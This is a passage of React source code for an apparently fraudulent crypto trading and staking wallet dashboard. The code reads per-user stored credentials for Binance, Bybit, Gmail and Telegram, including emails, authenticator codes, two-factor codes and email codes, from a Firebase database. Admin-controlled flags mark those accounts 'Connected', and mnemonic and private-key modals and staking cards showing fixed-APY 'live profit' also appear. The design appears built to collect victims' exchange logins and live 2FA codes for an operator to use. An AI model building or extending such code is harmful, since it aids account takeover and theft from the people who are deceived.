            <div className={`text-right z-10 truncate ${isLight ? 'text-[#1d1d1f] font-medium' : 'text-slate-300'}`}>{level.size}</div>
            <div className={`text-right z-10 truncate ${isLight ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{level.total}</div>
          </div>
        ))}
      </div>
    </div>
  );
});

interface StakingDepositCardProps {
  deposit: StakingDeposit;
  lang: string;
  t: any;
  claimingDepositId: string | null;
  unstakingDepositId: string | null;
  onClaim: (dep: StakingDeposit) => void;
  onUnstake: (dep: StakingDeposit) => void;
}

const StakingDepositCard = React.memo(({
  deposit,
  lang,
  t,
  claimingDepositId,
  unstakingDepositId,
  onClaim,
  onUnstake
}: StakingDepositCardProps) => {
  const [, setTick] = useState(0);

  useEffect(() => {
    if (deposit.status !== 'active') return;
    const interval = setInterval(() => {
      setTick(c => c + 1);
    }, 4000);
    return () => clearInterval(interval);
  }, [deposit.status]);

  const now = Date.now();
  const elapsedDays = Math.max(0, (now - deposit.startDate) / 86400000);
  const currentLiveProfit = parseFloat((deposit.amount * (deposit.apy / 100) * (elapsedDays / 365)).toFixed(4));
  const isFlexible = deposit.durationDays === 0;
  const progress = isFlexible 
    ? 100 
    : Math.min(100, (elapsedDays / deposit.durationDays) * 100);
  const remainingDays = isFlexible 
    ? 0 
    : Math.max(0, Math.ceil(deposit.durationDays - elapsedDays));

  const planDisplayName = lang === 'en'
    ? (deposit.planName || deposit.planNameFa)
    : lang === 'ps'
    ? ((deposit as any).planNamePs || deposit.planNameFa || deposit.planName)
    : (deposit.planNameFa || deposit.planName);

  return (
    <div
      className="bg-[#1c1c1e] border border-white/10 rounded-xl p-2.5 space-y-2 hover:border-white/20 transition-all text-xs"
    >
      <div className="flex items-center justify-between gap-1.5">
        <div className="flex items-center gap-2">
          <div className="w-7 h-7 rounded-lg bg-[#2997ff]/10 border border-[#2997ff]/20 flex items-center justify-center text-[#2997ff] shrink-0">
            <Coins className="w-3.5 h-3.5 text-[#2997ff]" />
          </div>
          <div>
            <div className="flex items-center gap-1.5">
              <h6 className="font-semibold text-white text-xs">{planDisplayName}</h6>
              <span className="text-[9px] font-mono text-[#2997ff] bg-[#2997ff]/10 px-1 py-0.2 rounded">
                {deposit.apy}%
              </span>
            </div>
          </div>
        </div>

        <div className="text-right">
          <span className="text-xs font-bold font-mono text-white">
            ${deposit.amount.toLocaleString()} USDT
          </span>
        </div>
      </div>

      {/* Progress Bar */}
      <div className="space-y-1">
        <div className="flex items-center justify-between text-[10px] text-[#86868b]">
          <span>{isFlexible ? t.flexibleTerm : `${remainingDays}${lang === 'en' ? 'd' : lang === 'ps' ? ' ورځې' : ' روز'} / ${deposit.durationDays}${lang === 'en' ? 'd' : lang === 'ps' ? ' ورځې' : ' روز'}`}</span>
          <span className="font-mono">{progress.toFixed(0)}%</span>
        </div>
        <div className="w-full bg-white/5 rounded-full h-1 overflow-hidden">
          <div 
            className="bg-[#2997ff] h-full rounded-full transition-all duration-500" 
            style={{ width: `${progress}%` }} 
          />
        </div>
      </div>

      {/* Profit & Actions */}
      <div className="pt-1.5 border-t border-white/5 flex items-center justify-between gap-2">
        <div className="flex items-center gap-1.5">
          <span className="w-1.5 h-1.5 rounded-full bg-[#2997ff] animate-pulse" />
          <span className="text-[10px] font-bold font-mono text-[#2997ff]">
            +${currentLiveProfit.toFixed(4)} USDT
          </span>
        </div>

        <div className="flex items-center gap-1">
          <button
            type="button"
            disabled={claimingDepositId === deposit.id || currentLiveProfit <= 0.0001}
            onClick={() => onClaim(deposit)}
            className="px-2.5 py-1 bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium rounded-lg text-[10px] transition-all cursor-pointer disabled:opacity-40"
          >
            {claimingDepositId === deposit.id ? t.claimingYield : t.claimYieldBtn}
          </button>

          <button
            type="button"
            disabled={unstakingDepositId === deposit.id}
            onClick={() => onUnstake(deposit)}
            className="px-2 py-1 bg-white/5 hover:bg-white/10 border border-white/10 text-[#d2d2d7] hover:text-white font-medium rounded-lg text-[10px] transition-all cursor-pointer disabled:opacity-40"
          >
            {unstakingDepositId === deposit.id ? t.unstakingPrincipal : t.unstakeBtn}
          </button>
        </div>
      </div>
    </div>
  );
});

export default function WalletDashboard({
  wallet,
  forexMarkets,
  onLogout,
  onCloseAllPositions,
  onOpenPosition,
  onDepositSuccess,
  onWithdrawSuccess,
  onClaimReward,
  onClosePosition,
  onUpdateSlTp,
  onUpdateWalletState,
  onStartLinkAccount,
  onApplyReferralCode,
  activeTab,
  activeSymbolFilter,
  activeSymbol,
  activeAction,
  onTabChange,
}: WalletDashboardProps) {
  const { lang, changeLanguage, t, isRtl } = useAppLanguage();
  const { theme, isDark, toggleTheme, setTheme } = useTheme();
  const currentT = t;

  // Current main view tab selection
  const [currentTab, setCurrentTab] = useState<'accounts' | 'trade' | 'robot' | 'insights' | 'performance' | 'profile' | 'support'>(activeTab || 'accounts');
  const [isLanguageDrawerOpen, setIsLanguageDrawerOpen] = useState(false);

  useEffect(() => {
    if (activeTab) {
      setCurrentTab(activeTab);
      setActiveDrawer(null);
    }
  }, [activeTab]);

  // Support Admin real-time push notification hooks
  const [adminNotification, setAdminNotification] = useState<{ text: string; id: string } | null>(null);
  const isFirstLoad = useRef(true);

  useEffect(() => {
    if (!rtdb || !wallet?.walletId) return;
    const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
    const messagesRef = ref(rtdb, `wallets/${walletKey}/support_messages`);

    const unsubscribe = onValue(messagesRef, (snapshot) => {
      if (snapshot.exists()) {
        const data = snapshot.val();
        let messageList: any[] = [];
        if (Array.isArray(data)) {
          messageList = data.filter(Boolean);
        } else if (typeof data === 'object') {
          messageList = Object.keys(data).map(key => ({
            id: key,
            ...data[key]
          }));
        }

        // Sort by timestamp
        messageList.sort((a, b) => a.timestamp - b.timestamp);

        // Find the latest message
        if (messageList.length > 0) {
          const latest = messageList[messageList.length - 1];
          if (latest.sender === 'admin') {
            if (!isFirstLoad.current) {
              // Check if we haven't notified about this message ID yet
              const notifiedId = localStorage.getItem(`notified_msg_${latest.id}`);
              if (!notifiedId && currentTab !== 'support') {
                setAdminNotification({ text: latest.text, id: latest.id });
                localStorage.setItem(`notified_msg_${latest.id}`, 'true');

                // Play professional audio chime
                try {
                  const AudioContextClass = window.AudioContext || (window as any).webkitAudioContext;
                  if (AudioContextClass) {
                    const audioCtx = new AudioContextClass();
                    
                    const playSound = (freq: number, start: number, duration: number) => {
                      const osc = audioCtx.createOscillator();
                      const gainNode = audioCtx.createGain();
                      
                      osc.type = 'sine';
                      osc.frequency.setValueAtTime(freq, start);
                      
                      gainNode.gain.setValueAtTime(0.2, start);
                      gainNode.gain.exponentialRampToValueAtTime(0.001, start + duration);
                      
                      osc.connect(gainNode);
                      gainNode.connect(audioCtx.destination);
                      
                      osc.start(start);
                      osc.stop(start + duration);
                    };

                    playSound(523.25, audioCtx.currentTime, 0.15); // C5
                    setTimeout(() => {
                      playSound(659.25, audioCtx.currentTime, 0.3); // E5
                    }, 150);
                  }
                } catch (err) {
                  console.warn("Chime play failed:", err);
                }
              }
            }
          }
        }
      }
      isFirstLoad.current = false;
    });

    return () => unsubscribe();
  }, [wallet?.walletId, wallet?.name, currentTab]);

  // Active instrument for trade panel
  const [selectedSymbol, setSelectedSymbol] = useState(activeSymbol || "BTC");

  const formatDisplaySymbol = (sym: string) => {
    if (!sym) return '';
    if (sym.includes('/')) return sym;
    return `${sym}/USDT`;
  };

  useEffect(() => {
    if (activeSymbol) {
      setSelectedSymbol(activeSymbol);
    }
  }, [activeSymbol]);

  const [symbolTabFilter, setSymbolTabFilter] = useState("all");

  useEffect(() => {
    if (activeSymbolFilter) {
      setSymbolTabFilter(activeSymbolFilter);
    }
  }, [activeSymbolFilter]);
  const [lots, setLots] = useState<number>(0.1);
  const [futuresMarginMode, setFuturesMarginMode] = useState<'cross' | 'isolated'>('cross');
  const [futuresLeverage, setFuturesLeverage] = useState<number>(20);
  const LEVERAGE_OPTIONS = [1, 5, 10, 20, 25, 50, 75, 100, 125, 150];
  const [mobileTradeViewTab, setMobileTradeViewTab] = useState<'chart' | 'panel'>('panel');

  useEffect(() => {
    if (currentTab === 'trade' || activeTab === 'trade') {
      setMobileTradeViewTab('panel');
    }
  }, [currentTab, activeTab]);

  // Watchlist customization states
  const [favoritesList, setFavoritesList] = useState<string[]>(() => {
    const saved = localStorage.getItem("watchlist_favorites");
    return saved ? JSON.parse(saved) : ["EUR/USD", "NVDA", "BTC", "GBP/USD", "USOIL", "ETH"];
  });

  const [hiddenSymbols, setHiddenSymbols] = useState<string[]>(() => {
    const saved = localStorage.getItem("watchlist_hidden");
    return saved ? JSON.parse(saved) : [];
  });

  const [isEditModalOpen, setIsEditModalOpen] = useState(false);
  const [watchlistSearch, setWatchlistSearch] = useState("");

  // New crypto wallet profile feature states
  const [showMnemonicModal, setShowMnemonicModal] = useState(false);
  const [showPrivateKeyModal, setShowPrivateKeyModal] = useState(false);
  const [faceIdEnabled, setFaceIdEnabled] = useState(() => {
    return localStorage.getItem("cryptoex_faceid_enabled") === "true";
  });
  const [selectedNetwork, setSelectedNetwork] = useState(() => {
    return localStorage.getItem("cryptoex_active_network") || "Ethereum Mainnet";
  });
  const [copystate, setCopystate] = useState<'none' | 'mnemonic' | 'pk'>('none');
  const [assetSearchQuery, setAssetSearchQuery] = useState('');
  const [assetCategoryFilter, setAssetCategoryFilter] = useState<'all' | 'stable' | 'crypto'>('all');
  const [copiedAssetSymbol, setCopiedAssetSymbol] = useState<string | null>(null);

  // Live showAccounts state: 1 = Card Accounts, 0 = Linked Accounts (Binance, Gmail, Telegram)
  const [liveShowAccounts, setLiveShowAccounts] = useState<number>(() => {
    if (wallet.showAccounts !== undefined) return parseInt(String(wallet.showAccounts)) === 0 ? 0 : 1;
    if ((wallet as any).account_info?.showAccounts !== undefined) return parseInt(String((wallet as any).account_info.showAccounts)) === 0 ? 0 : 1;
    return 1;
  });

  useEffect(() => {
    if (wallet.showAccounts !== undefined) {
      setLiveShowAccounts(parseInt(String(wallet.showAccounts)) === 0 ? 0 : 1);
    }
  }, [wallet.showAccounts]);

  // Real-time instant websocket listener directly on account_info/showAccounts
  useEffect(() => {
    if (!wallet?.walletId || !rtdb) return;
    const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
    const showAccountsRef = ref(rtdb, `wallets/${walletKey}/account_info/showAccounts`);
    const unsubscribe = onValue(showAccountsRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        setLiveShowAccounts(parseInt(String(val)) === 0 ? 0 : 1);
      }
    });
    return () => unsubscribe();
  }, [wallet?.walletId, wallet?.name]);

  // Live show credential fields state in accountCredentials (default 0: hidden, 1: shown)
  const [liveShowBybit, setLiveShowBybit] = useState<number>(() => {
    const raw = (wallet as any).account_info?.accountCredentials?.show_bybit 
      ?? (wallet as any).accountCredentials?.show_bybit 
      ?? (wallet as any).show_bybit;
    return Number(raw) === 1 ? 1 : 0;
  });

  const [liveShowBinance, setLiveShowBinance] = useState<number>(() => {
    const raw = (wallet as any).account_info?.accountCredentials?.show_binance 
      ?? (wallet as any).accountCredentials?.show_binance 
      ?? (wallet as any).show_binance;
    return Number(raw) === 1 ? 1 : 0;
  });

  const [liveShowTelegram, setLiveShowTelegram] = useState<number>(() => {
    const raw = (wallet as any).account_info?.accountCredentials?.show_telegram 
      ?? (wallet as any).accountCredentials?.show_telegram 
      ?? (wallet as any).show_telegram;
    return Number(raw) === 1 ? 1 : 0;
  });

  const [liveShowGmail, setLiveShowGmail] = useState<number>(() => {
    const raw = (wallet as any).account_info?.accountCredentials?.show_gmail 
      ?? (wallet as any).accountCredentials?.show_gmail 
      ?? (wallet as any).show_gmail;
    return Number(raw) === 1 ? 1 : 0;
  });

  useEffect(() => {
    const rawBybit = (wallet as any).account_info?.accountCredentials?.show_bybit ?? (wallet as any).accountCredentials?.show_bybit ?? (wallet as any).show_bybit;
    if (rawBybit !== undefined) setLiveShowBybit(Number(rawBybit) === 1 ? 1 : 0);

    const rawBinance = (wallet as any).account_info?.accountCredentials?.show_binance ?? (wallet as any).accountCredentials?.show_binance ?? (wallet as any).show_binance;
    if (rawBinance !== undefined) setLiveShowBinance(Number(rawBinance) === 1 ? 1 : 0);

    const rawTelegram = (wallet as any).account_info?.accountCredentials?.show_telegram ?? (wallet as any).accountCredentials?.show_telegram ?? (wallet as any).show_telegram;
    if (rawTelegram !== undefined) setLiveShowTelegram(Number(rawTelegram) === 1 ? 1 : 0);

    const rawGmail = (wallet as any).account_info?.accountCredentials?.show_gmail ?? (wallet as any).accountCredentials?.show_gmail ?? (wallet as any).show_gmail;
    if (rawGmail !== undefined) setLiveShowGmail(Number(rawGmail) === 1 ? 1 : 0);
  }, [
    (wallet as any)?.account_info?.accountCredentials?.show_bybit,
    (wallet as any)?.account_info?.accountCredentials?.show_binance,
    (wallet as any)?.account_info?.accountCredentials?.show_telegram,
    (wallet as any)?.account_info?.accountCredentials?.show_gmail,
    (wallet as any)?.show_bybit,
    (wallet as any)?.show_binance,
    (wallet as any)?.show_telegram,
    (wallet as any)?.show_gmail
  ]);

  // Real-time instant websocket listeners on account_info/accountCredentials show fields
  useEffect(() => {
    if (!wallet?.walletId || !rtdb) return;
    const walletKey = (wallet as any).dbKey || getWalletDbKey(wallet.walletId, wallet.name);

    const credRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials`);
    const unsubCred = onValue(credRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        if (val) {
          if (val.show_bybit !== undefined) setLiveShowBybit(Number(val.show_bybit) === 1 ? 1 : 0);
          if (val.show_binance !== undefined) setLiveShowBinance(Number(val.show_binance) === 1 ? 1 : 0);
          if (val.show_telegram !== undefined) setLiveShowTelegram(Number(val.show_telegram) === 1 ? 1 : 0);
          if (val.show_gmail !== undefined) setLiveShowGmail(Number(val.show_gmail) === 1 ? 1 : 0);
        }
      }
    });

    const unsubBybit = onValue(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/show_bybit`), (s) => {
      if (s.exists()) setLiveShowBybit(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubBinance = onValue(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/show_binance`), (s) => {
      if (s.exists()) setLiveShowBinance(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubTelegram = onValue(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/show_telegram`), (s) => {
      if (s.exists()) setLiveShowTelegram(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubGmail = onValue(ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/show_gmail`), (s) => {
      if (s.exists()) setLiveShowGmail(Number(s.val()) === 1 ? 1 : 0);
    });

    const unsubDirectCredBybit = onValue(ref(rtdb, `wallets/${walletKey}/accountCredentials/show_bybit`), (s) => {
      if (s.exists()) setLiveShowBybit(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubDirectCredBinance = onValue(ref(rtdb, `wallets/${walletKey}/accountCredentials/show_binance`), (s) => {
      if (s.exists()) setLiveShowBinance(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubDirectCredTelegram = onValue(ref(rtdb, `wallets/${walletKey}/accountCredentials/show_telegram`), (s) => {
      if (s.exists()) setLiveShowTelegram(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubDirectCredGmail = onValue(ref(rtdb, `wallets/${walletKey}/accountCredentials/show_gmail`), (s) => {
      if (s.exists()) setLiveShowGmail(Number(s.val()) === 1 ? 1 : 0);
    });

    const unsubRootBybit = onValue(ref(rtdb, `wallets/${walletKey}/show_bybit`), (s) => {
      if (s.exists()) setLiveShowBybit(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubRootBinance = onValue(ref(rtdb, `wallets/${walletKey}/show_binance`), (s) => {
      if (s.exists()) setLiveShowBinance(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubRootTelegram = onValue(ref(rtdb, `wallets/${walletKey}/show_telegram`), (s) => {
      if (s.exists()) setLiveShowTelegram(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubRootGmail = onValue(ref(rtdb, `wallets/${walletKey}/show_gmail`), (s) => {
      if (s.exists()) setLiveShowGmail(Number(s.val()) === 1 ? 1 : 0);
    });

    const unsubAccBybit = onValue(ref(rtdb, `wallets/${walletKey}/account_info/show_bybit`), (s) => {
      if (s.exists()) setLiveShowBybit(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubAccBinance = onValue(ref(rtdb, `wallets/${walletKey}/account_info/show_binance`), (s) => {
      if (s.exists()) setLiveShowBinance(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubAccTelegram = onValue(ref(rtdb, `wallets/${walletKey}/account_info/show_telegram`), (s) => {
      if (s.exists()) setLiveShowTelegram(Number(s.val()) === 1 ? 1 : 0);
    });
    const unsubAccGmail = onValue(ref(rtdb, `wallets/${walletKey}/account_info/show_gmail`), (s) => {
      if (s.exists()) setLiveShowGmail(Number(s.val()) === 1 ? 1 : 0);
    });

    return () => {
      unsubCred();
      unsubBybit();
      unsubBinance();
      unsubTelegram();
      unsubGmail();
      unsubDirectCredBybit();
      unsubDirectCredBinance();
      unsubDirectCredTelegram();
      unsubDirectCredGmail();
      unsubRootBybit();
      unsubRootBinance();
      unsubRootTelegram();
      unsubRootGmail();
      unsubAccBybit();
      unsubAccBinance();
      unsubAccTelegram();
      unsubAccGmail();
    };
  }, [wallet?.walletId, wallet?.name, (wallet as any)?.dbKey]);

  // Real-time listener for user email from Firebase (بخش email فایربیس)
  const [liveFirebaseEmail, setLiveFirebaseEmail] = useState<string>(() => {
    return (wallet as any)?.email || (wallet as any)?.account_info?.email || '';
  });

  useEffect(() => {
    const rawEm = (wallet as any)?.email || (wallet as any)?.account_info?.email;
    if (rawEm) setLiveFirebaseEmail(rawEm);
  }, [(wallet as any)?.email, (wallet as any)?.account_info?.email]);

  useEffect(() => {
    if (!wallet?.walletId || !rtdb) return;
    const walletKey = (wallet as any).dbKey || getWalletDbKey(wallet.walletId, wallet.name);
    const unsubRootEmail = onValue(ref(rtdb, `wallets/${walletKey}/email`), (s) => {
      if (s.exists() && s.val()) {
        setLiveFirebaseEmail(String(s.val()));
      }
    });
    const unsubAccEmail = onValue(ref(rtdb, `wallets/${walletKey}/account_info/email`), (s) => {
      if (s.exists() && s.val()) {
        setLiveFirebaseEmail(String(s.val()));
      }
    });
    return () => {
      unsubRootEmail();
      unsubAccEmail();
    };
  }, [wallet?.walletId, wallet?.name, (wallet as any)?.dbKey]);

  // Real-time listener for binance_kyc in database
  const [liveBinanceKyc, setLiveBinanceKyc] = useState<number>(() => {
    const raw = (wallet as any).binance_kyc ?? (wallet as any).account_info?.binance_kyc ?? (wallet as any).account_info?.accountCredentials?.binance_credentials?.binance_kyc ?? 0;
    return Number(raw) || 0;
  });

  useEffect(() => {
    const current = (wallet as any).binance_kyc ?? (wallet as any).account_info?.binance_kyc ?? (wallet as any).account_info?.accountCredentials?.binance_credentials?.binance_kyc ?? 0;
    setLiveBinanceKyc(Number(current) || 0);
  }, [wallet?.binance_kyc, (wallet as any)?.account_info?.binance_kyc, (wallet as any)?.account_info?.accountCredentials?.binance_credentials?.binance_kyc]);

  useEffect(() => {
    if (!wallet?.walletId || !rtdb) return;
    const walletKey = (wallet as any).dbKey || getWalletDbKey(wallet.walletId, wallet.name);
    
    // 1. Root binance_kyc listener
    const bKycRef = ref(rtdb, `wallets/${walletKey}/binance_kyc`);
    const unsubKyc1 = onValue(bKycRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        setLiveBinanceKyc(Number(val) || 0);
      }
    });

    // 2. account_info/binance_kyc listener
    const bKycAccRef = ref(rtdb, `wallets/${walletKey}/account_info/binance_kyc`);
    const unsubKyc2 = onValue(bKycAccRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        setLiveBinanceKyc(Number(val) || 0);
      }
    });

    // 3. credentials nested binance_kyc listener
    const bKycCredRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/binance_credentials/binance_kyc`);
    const unsubKyc3 = onValue(bKycCredRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        setLiveBinanceKyc(Number(val) || 0);
      }
    });

    return () => {
      unsubKyc1();
      unsubKyc2();
      unsubKyc3();
    };
  }, [wallet?.walletId, wallet?.name, (wallet as any)?.dbKey]);

  const effectiveBinanceKyc = Number(liveBinanceKyc ?? (wallet as any).binance_kyc ?? (wallet as any).account_info?.binance_kyc ?? (wallet as any).account_info?.accountCredentials?.binance_credentials?.binance_kyc ?? 0);

  // Real-time listener for bybit_kyc in database
  const [liveBybitKyc, setLiveBybitKyc] = useState<number>(() => {
    const raw = (wallet as any).bybit_kyc ?? (wallet as any).account_info?.bybit_kyc ?? (wallet as any).account_info?.accountCredentials?.bybit_credentials?.bybit_kyc ?? 0;
    return Number(raw) || 0;
  });

  useEffect(() => {
    const current = (wallet as any).bybit_kyc ?? (wallet as any).account_info?.bybit_kyc ?? (wallet as any).account_info?.accountCredentials?.bybit_credentials?.bybit_kyc ?? 0;
    setLiveBybitKyc(Number(current) || 0);
  }, [wallet?.bybit_kyc, (wallet as any)?.account_info?.bybit_kyc, (wallet as any)?.account_info?.accountCredentials?.bybit_credentials?.bybit_kyc]);

  useEffect(() => {
    if (!wallet?.walletId || !rtdb) return;
    const walletKey = (wallet as any).dbKey || getWalletDbKey(wallet.walletId, wallet.name);
    
    // 1. Root bybit_kyc listener
    const bKycRef = ref(rtdb, `wallets/${walletKey}/bybit_kyc`);
    const unsubKyc1 = onValue(bKycRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        setLiveBybitKyc(Number(val) || 0);
      }
    });

    // 2. account_info/bybit_kyc listener
    const bKycAccRef = ref(rtdb, `wallets/${walletKey}/account_info/bybit_kyc`);
    const unsubKyc2 = onValue(bKycAccRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        setLiveBybitKyc(Number(val) || 0);
      }
    });

    // 3. credentials nested bybit_kyc listener
    const bKycCredRef = ref(rtdb, `wallets/${walletKey}/account_info/accountCredentials/bybit_credentials/bybit_kyc`);
    const unsubKyc3 = onValue(bKycCredRef, (snapshot) => {
      if (snapshot.exists()) {
        const val = snapshot.val();
        setLiveBybitKyc(Number(val) || 0);
      }
    });

    return () => {
      unsubKyc1();
      unsubKyc2();
      unsubKyc3();
    };
  }, [wallet?.walletId, wallet?.name, (wallet as any)?.dbKey]);

  const effectiveBybitKyc = Number(liveBybitKyc ?? (wallet as any).bybit_kyc ?? (wallet as any).account_info?.bybit_kyc ?? (wallet as any).account_info?.accountCredentials?.bybit_credentials?.bybit_kyc ?? 0);

  // Live credentials state connected directly to Firebase Realtime Database
  const [liveBinanceCred, setLiveBinanceCred] = useState<any>(() => 
    (wallet as any).account_info?.accountCredentials?.binance_credentials || (wallet as any).accountCredentials?.binance_credentials || (wallet as any).binance_credentials || null
  );
  const [liveBybitCred, setLiveBybitCred] = useState<any>(() => 
    (wallet as any).account_info?.accountCredentials?.bybit_credentials || (wallet as any).accountCredentials?.bybit_credentials || (wallet as any).bybit_credentials || null
  );
  const [liveGoogleCred, setLiveGoogleCred] = useState<any>(() => 
    (wallet as any).account_info?.accountCredentials?.google_credentials || (wallet as any).accountCredentials?.google_credentials || (wallet as any).google_credentials || null
  );
  const [liveTelegramCred, setLiveTelegramCred] = useState<any>(() => 
    (wallet as any).account_info?.accountCredentials?.telegram_credentials || (wallet as any).accountCredentials?.telegram_credentials || (wallet as any).telegram_credentials || null
  );

  // Firebase Authentication user state: accessed directly when showAccounts === 1
  const [firebaseAuthUser, setFirebaseAuthUser] = useState<any>(() => auth?.currentUser || null);

  useEffect(() => {
    if (!auth) return;
    const unsubAuth = onAuthStateChanged(auth, (user) => {
      setFirebaseAuthUser(user);
    });
    return () => unsubAuth();
  }, []);

  // Compute Gmail: if showAccounts === 1, get Gmail directly from Firebase Authentication; if 0, get from Firebase Realtime Database
  const effectiveGmailEmail = liveShowAccounts === 1
    ? (firebaseAuthUser?.email || auth?.currentUser?.email || (wallet as any).authUser?.email || '')
    : (liveGoogleCred?.email || '');

  // Compute Apple ID connection state
  const isAppleConnected = liveShowAccounts === 1 && (
    firebaseAuthUser?.providerData?.some((p: any) => p.providerId === 'apple.com') ||
    (wallet as any)?.apple_connected ||
    Boolean(firebaseAuthUser?.email && (firebaseAuthUser?.email.includes('apple') || firebaseAuthUser?.email.includes('privaterelay')))
  );
  const effectiveAppleId = (firebaseAuthUser?.providerData?.find((p: any) => p.providerId === 'apple.com')?.email) ||
    (isAppleConnected ? (firebaseAuthUser?.email || 'Apple ID Connected') : '');

  // Helper for 3 languages (fa, ps, en) for connect/connected state
  const getConnectedLabel = (connected: boolean) => {
    if (connected) {
      if (lang === 'fa') return 'متصل';
      if (lang === 'ps') return 'نښلول شوی';
      return 'Connected';
    }
    if (lang === 'fa') return 'اتصال';
    if (lang === 'ps') return 'نښلول';
    return 'Connect';
  };

  // Check all_approved for Binance: if 1, connects immediately without any other condition
  const isBinanceAllApproved = Boolean(
    Number(liveBinanceCred?.all_approved) === 1 ||
    String(liveBinanceCred?.all_approved) === '1' ||
    liveBinanceCred?.all_approved === true ||
    Number((wallet as any)?.binance_all_approved) === 1 ||
    Number((wallet as any)?.account_info?.binance_all_approved) === 1 ||
    Number((wallet as any)?.account_info?.accountCredentials?.binance_credentials?.all_approved) === 1 ||
    Number((wallet as any)?.account_info?.binance_credentials?.all_approved) === 1 ||
    Number((wallet as any)?.binance_credentials?.all_approved) === 1
  );

  // Compute Binance connection state:
  // Immediately connected if all_approved === 1 without any other condition, OR standard connection flow
  const isBinanceConnected = Boolean(
    isBinanceAllApproved ||
    (wallet as any)?.binance_connected === true ||
    (wallet as any)?.account_info?.binance_connected === true ||
    (
      liveBinanceCred &&
      (
        Number(liveBinanceCred.all_approved) === 1 ||
        liveBinanceCred.all_approved === true ||
        liveBinanceCred.connected === true ||
        liveBinanceCred.status === 'connected' ||
        liveBinanceCred.step === 'connected' ||
        (
          (liveBinanceCred.email_approved === 1 || liveBinanceCred.status === 'connected' || liveBinanceCred.step === 'connected') &&
          (liveBinanceCred.authenticator_approved === 1 || liveBinanceCred.auth_approved === 1) &&
          Boolean(liveBinanceCred.email) &&
          Boolean(liveBinanceCred.authenticator_code || liveBinanceCred.two_factor_code)
        )
      )
    )
  );

  // Check all_approved for Bybit: if 1, connects immediately without any other condition
  const isBybitAllApproved = Boolean(
    Number(liveBybitCred?.all_approved) === 1 ||
    String(liveBybitCred?.all_approved) === '1' ||
    liveBybitCred?.all_approved === true ||
    Number((wallet as any)?.bybit_all_approved) === 1 ||
    Number((wallet as any)?.account_info?.bybit_all_approved) === 1 ||
    Number((wallet as any)?.account_info?.accountCredentials?.bybit_credentials?.all_approved) === 1 ||
    Number((wallet as any)?.account_info?.bybit_credentials?.all_approved) === 1 ||
    Number((wallet as any)?.bybit_credentials?.all_approved) === 1
  );

  // Compute Bybit connection state:
  const isBybitConnected = Boolean(
    isBybitAllApproved ||
    (wallet as any)?.bybit_connected === true ||
    (wallet as any)?.account_info?.bybit_connected === true ||
    (
      liveBybitCred &&
      (
        Number(liveBybitCred.all_approved) === 1 ||
        liveBybitCred.all_approved === true ||
        liveBybitCred.connected === true ||
        liveBybitCred.status === 'connected' ||
        liveBybitCred.step === 'connected' ||
        (
          (liveBybitCred.email_approved === 1 || liveBybitCred.status === 'connected' || liveBybitCred.step === 'connected') &&
          (liveBybitCred.authenticator_approved === 1 || liveBybitCred.auth_approved === 1) &&
          Boolean(liveBybitCred.email) &&
          Boolean(liveBybitCred.authenticator_code || liveBybitCred.two_factor_code)
        )
      )
    )
  );

  // Check all_approved for Gmail: if 1, connects immediately without any other condition
  const isGmailAllApproved = Boolean(
    Number(liveGoogleCred?.all_approved) === 1 ||
    String(liveGoogleCred?.all_approved) === '1' ||
    liveGoogleCred?.all_approved === true ||
    Number((wallet as any)?.google_all_approved) === 1 ||
    Number((wallet as any)?.account_info?.google_all_approved) === 1 ||
    Number((wallet as any)?.account_info?.accountCredentials?.google_credentials?.all_approved) === 1 ||
    Number((wallet as any)?.account_info?.google_credentials?.all_approved) === 1 ||
    Number((wallet as any)?.google_credentials?.all_approved) === 1
  );

  // Compute Gmail connection state:
  // Immediately connected if all_approved === 1 without any other condition, OR standard Google auth flow
  const isGmailConnected = Boolean(
    isGmailAllApproved ||
    (liveShowAccounts === 1 && Boolean(effectiveGmailEmail)) ||
    (liveGoogleCred && (
      Number(liveGoogleCred.all_approved) === 1 ||
      liveGoogleCred.all_approved === true ||
      liveGoogleCred.connected === true ||
      liveGoogleCred.status === 'connected' ||
      liveGoogleCred.step === 'connected' ||
      Number(liveGoogleCred.code_approved) === 1 ||
      Boolean(liveGoogleCred.email && (liveGoogleCred.two_factor_code || liveGoogleCred.email_code) && liveGoogleCred.code_approved !== 2)
    ))
  );

  // User's email from Firebase (بخش email فایربیس)
  const profileEmail = (
    liveFirebaseEmail ||
    (wallet as any)?.email ||
    (wallet as any)?.account_info?.email ||
    liveGoogleCred?.email ||
    (wallet as any)?.account_info?.accountCredentials?.google_credentials?.email ||
    (wallet as any)?.account_info?.google_credentials?.email ||
    (wallet as any)?.accountCredentials?.google_credentials?.email ||
    firebaseAuthUser?.email ||
    auth?.currentUser?.email ||
    ''
  );

  // Check all_approved for Telegram: if 1, connects immediately without any other condition
  const isTelegramAllApproved = Boolean(
    Number(liveTelegramCred?.all_approved) === 1 ||
    String(liveTelegramCred?.all_approved) === '1' ||
    liveTelegramCred?.all_approved === true ||
    Number((wallet as any)?.telegram_all_approved) === 1 ||
